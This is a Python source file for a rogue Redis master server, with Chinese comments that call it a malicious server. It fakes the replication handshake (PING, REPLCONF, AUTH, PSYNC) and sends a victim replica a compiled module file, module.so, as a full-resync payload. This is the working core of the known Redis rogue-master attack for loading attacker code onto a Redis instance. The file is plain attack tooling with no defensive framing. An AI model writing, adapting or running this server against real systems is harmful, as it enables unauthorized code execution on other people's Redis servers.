import socket
from utils import din, dout, CLRF

class RogueServer:
    def __init__(self, lport, payload, silent=False):
        self._port = lport
        self._payload = payload
        self._silent = silent
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind(('0.0.0.0', self._port))
        # self._sock.settimeout(120)
        self._sock.listen(10)

    def handle(self, data):
        """处理Redis主从复制请求"""
        resp = ""
        phase = 0
        
        if data.find("PING") > -1:
            resp = "+PONG" + CLRF
            phase = 1
        elif data.find("REPLCONF") > -1:
            resp = "+OK" + CLRF
            phase = 2
        elif data.find("AUTH") > -1:
            resp = "+OK" + CLRF
            phase = 3
        elif data.find("PSYNC") > -1 or data.find("SYNC") > -1:
            resp = "+FULLRESYNC " + "Z" * 40 + " 0" + CLRF
            resp += "$" + str(len(self._payload)) + CLRF
            resp = resp.encode()
            resp += self._payload + CLRF.encode()
            phase = 4
            
        return resp, phase

    def close(self):
        self._sock.close()

    def start(self):
        """启动恶意服务器"""
        print("[*] Starting rogue server on port {}".format(self._port))
        try:
            cli, addr = self._sock.accept()
            print("\033[92m[+]\033[0m Accepted connection from {}:{}".format(addr[0], addr[1]))
            
            while True:
                data = din(cli, 1024, self._silent)
                if len(data) == 0:
                    break
                    
                resp, phase = self.handle(data)
                dout(cli, resp, self._silent)
                
                if phase == 4:
                    print("[*] Payload delivered successfully")
                    break
                    
        except socket.timeout:
            print("[-] Server timeout, no connections received")
        except Exception as e:
            print("\033[1;31;m[-]\033[0m Server error: {}".format(e))
        finally:
            self.close()

if __name__ == "__main__":

    lport = "21000"
    payload = open("module.so", "rb").read()
    
    rogue_server = RogueServer(
        int(lport), 
        payload
    )
    rogue_server.start()